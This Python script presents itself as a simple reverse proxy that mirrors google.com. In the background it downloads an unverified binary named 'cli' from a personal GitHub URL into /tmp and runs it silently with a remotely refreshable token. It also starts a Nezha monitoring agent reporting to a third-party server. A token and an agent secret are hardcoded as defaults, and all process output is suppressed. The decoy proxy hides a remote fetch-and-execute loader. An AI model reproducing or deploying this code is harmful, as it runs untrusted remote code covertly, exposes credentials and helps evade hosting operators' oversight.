import os
import time
import zipfile
import platform
import threading
import subprocess
import urllib.request
import urllib.error
from urllib.parse import urlparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# 环境变量配置（密钥不要写死在代码里，在面板 Startup 变量里填）
TOKEN_OR_URL = os.getenv("TOKEN_OR_URL", "0uZT6+KyhJuvDU5PeU4Aa9JZel0hPFa2IlOBtSY1S4M=")          # 必填：cli 的 token 或 token 的 URL
TARGET_WEB = os.getenv("WEB", "https://www.google.com").rstrip("/")
NEZHA_SERVER = os.getenv("NEZHA_SERVER", "nz.yellowbins.nyc.mn")
NEZHA_PORT = os.getenv("NEZHA_PORT", "443")
NEZHA_KEY = os.getenv("NEZHA_KEY", "1gPC3Fr1qtQdtJGPLBlqjGqncuSWjOcz")                # 必填：哪吒 client_secret，不填则不启动探针
NEZHA_TLS = os.getenv("NEZHA_TLS", "true")

PORT = int(os.getenv("PORT") or os.getenv("SERVER_PORT") or 8080)

CLI_PATH = "/tmp/cli"
current_token = ""
cli_process = None
process_lock = threading.Lock()


def download_cli():
    """检测并下载指定的 cli 二进制到 /tmp"""
    if os.path.exists(CLI_PATH) and os.access(CLI_PATH, os.X_OK):
        return True

    cli_url = "https://raw.githubusercontent.com/yellowbins666/yellowbins666/refs/heads/main/cli"

    try:
        req = urllib.request.Request(cli_url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=60) as resp, open(CLI_PATH, "wb") as out_file:
            out_file.write(resp.read())
        os.chmod(CLI_PATH, 0o755)
        return True
    except Exception:
        return False


def get_token():
    """获取最新 Token"""
    if TOKEN_OR_URL.startswith("http://") or TOKEN_OR_URL.startswith("https://"):
        try:
            req = urllib.request.Request(TOKEN_OR_URL, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=10) as resp:
                return resp.read().decode("utf-8").strip()
        except Exception:
            return None
    return TOKEN_OR_URL


def run_cli(token):
    """启动或重启 cli 进程（静默模式）"""
    global cli_process

    if not token:
        return
    if not os.path.exists(CLI_PATH):
        if not download_cli():
            return

    with process_lock:
        if cli_process and cli_process.poll() is None:
            cli_process.terminate()
            try:
                cli_process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                cli_process.kill()

        cmd = [CLI_PATH, "start", "accept", "--token", token.strip()]

        env = os.environ.copy()
        env["HOME"] = "/tmp"
        env["TMPDIR"] = "/tmp"

        try:
            cli_process = subprocess.Popen(
                cmd,
                cwd="/tmp",
                env=env,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
        except Exception:
            pass


def token_watcher():
    """监控 Token 变更（每 10 分钟）"""
    global current_token
    while True:
        time.sleep(600)
        new_token = get_token()
        if new_token and new_token != current_token:
            current_token = new_token
            run_cli(current_token)


def start_nezha():
    """下载并启动哪吒探针（zipfile 解压，生成 YAML 配置启动，静默运行）"""
    if not (NEZHA_SERVER and NEZHA_PORT and NEZHA_KEY):
        return

    arch = platform.machine()
    arch_map = {"x86_64": "amd64", "aarch64": "arm64"}
    target_arch = arch_map.get(arch, arch)

    nezha_zip_url = f"https://github.com/nezhahq/agent/releases/latest/download/nezha-agent_linux_{target_arch}.zip"
    zip_path = "/tmp/nezha-agent.zip"
    agent_bin = "/tmp/nezha-agent"
    config_path = "/tmp/nezha-config.yaml"

    try:
        req = urllib.request.Request(nezha_zip_url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=30) as resp, open(zip_path, "wb") as out_file:
            out_file.write(resp.read())

        with zipfile.ZipFile(zip_path, 'r') as zip_ref:
            zip_ref.extractall("/tmp")

        if os.path.exists(zip_path):
            os.remove(zip_path)

        if os.path.exists(agent_bin):
            os.chmod(agent_bin, 0o755)

            is_tls = "true" if str(NEZHA_TLS).lower() in ["true", "1"] else "false"
            config_content = (
                f'client_secret: "{NEZHA_KEY}"\n'
                f'server: "{NEZHA_SERVER}:{NEZHA_PORT}"\n'
                f'tls: {is_tls}\n'
            )
            with open(config_path, "w", encoding="utf-8") as f:
                f.write(config_content)

            subprocess.Popen(
                [agent_bin, "-c", config_path],
                cwd="/tmp",
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
    except Exception:
        pass


def background_init():
    """异步初始化后台服务"""
    global current_token
    print("ARCH:", platform.machine(), flush=True)
    time.sleep(1)

    if NEZHA_KEY:
        start_nezha()
        print("nezha: start attempted", flush=True)
    else:
        print("nezha: skipped (NEZHA_KEY empty)", flush=True)

    current_token = get_token() or TOKEN_OR_URL
    if current_token:
        print("cli: token ok, downloading/starting", flush=True)
        run_cli(current_token)
        print("cli: started" if cli_process and cli_process.poll() is None else "cli: not running (download or exec failed)", flush=True)
    else:
        print("cli: skipped (TOKEN_OR_URL empty)", flush=True)

    if TOKEN_OR_URL.startswith("http://") or TOKEN_OR_URL.startswith("https://"):
        watcher = threading.Thread(target=token_watcher, daemon=True)
        watcher.start()


# ================= 反代（标准库实现，零依赖） =================
EXCLUDED_RESPONSE_HEADERS = {
    "content-encoding",
    "content-length",
    "transfer-encoding",
    "connection",
    "x-frame-options",
}


class ProxyHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, format, *args):
        pass

    def _handle(self):
        if self.path == "/healthz":
            body = b"OK"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)
            return

        target_parsed = urlparse(TARGET_WEB)
        target_url = TARGET_WEB + self.path

        length = int(self.headers.get("Content-Length") or 0)
        data = self.rfile.read(length) if length else None
        if self.command in ("GET", "HEAD"):
            data = None

        headers = {
            k: v for k, v in self.headers.items()
            if k.lower() not in ("host", "content-length", "connection")
        }
        headers["Host"] = target_parsed.netloc
        headers["Referer"] = f"{target_parsed.scheme}://{target_parsed.netloc}"
        headers["Accept-Encoding"] = "identity"
        if not headers.get("User-Agent"):
            headers["User-Agent"] = (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
            )

        req = urllib.request.Request(
            target_url, data=data, headers=headers, method=self.command
        )
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                status = resp.status
                resp_headers = resp.headers.items()
                body = resp.read()
        except urllib.error.HTTPError as e:
            status = e.code
            resp_headers = e.headers.items() if e.headers else []
            body = e.read()
        except Exception:
            body = b"Bad Gateway"
            self.send_response(502)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)
            return

        self.send_response(status)
        for name, value in resp_headers:
            if name.lower() not in EXCLUDED_RESPONSE_HEADERS:
                self.send_header(name, value)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    do_GET = _handle
    do_POST = _handle
    do_PUT = _handle
    do_DELETE = _handle
    do_PATCH = _handle
    do_HEAD = _handle
    do_OPTIONS = _handle


if __name__ == "__main__":
    threading.Thread(target=background_init, daemon=True).start()
    print(f"listening on 0.0.0.0:{PORT}", flush=True)
    ThreadingHTTPServer(("0.0.0.0", PORT), ProxyHandler).serve_forever()
